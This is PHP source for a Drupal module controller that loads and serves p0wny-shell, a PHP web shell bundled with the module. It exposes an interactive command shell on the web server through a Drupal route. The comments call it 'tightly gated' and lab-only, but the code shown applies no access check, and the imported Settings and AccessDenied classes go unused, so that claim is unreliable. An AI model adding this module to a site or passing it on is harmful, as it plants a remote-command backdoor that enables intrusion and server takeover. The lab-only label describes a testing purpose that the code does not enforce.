<?php

namespace Drupal\p0wny_shell\Controller;

use Drupal\Core\Controller\ControllerBase;
use Drupal\Core\Site\Settings;
use Symfony\Component\HttpFoundation\Response;
use Symfony\Component\HttpKernel\Exception\AccessDeniedHttpException;

/**
 * Controller that includes p0wny-shell in a tightly gated way.
 *
 * Enable ONLY in isolated, local labs.
 */
class P0wnyController extends ControllerBase {

  public function shell(): Response {
    // Resolve the bundled shell file.
    $module_path = \Drupal::service('extension.list.module')->getPath('p0wny_shell');
    $shell_path = DRUPAL_ROOT . '/' . $module_path . '/shell/shell.php';
    if (!is_file($shell_path)) {
      return new Response('shell.php not found in module.', 500);
    }

    // Run the shell script inside an output buffer. Note: the script may emit
    // headers (e.g., for download) and/or call exit(). That’s intentional.
    // We flush any content as-is and disable Drupal render caching.
    ob_start();
    include $shell_path; // the script prints its own HTML/JS
    $content = ob_get_clean();

    $resp = new Response($content);
    $resp->headers->set('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    $resp->headers->set('Pragma', 'no-cache');
    $resp->headers->set('X-Frame-Options', 'DENY');
    $resp->headers->set('X-Content-Type-Options', 'nosniff');
    return $resp;
  }

}
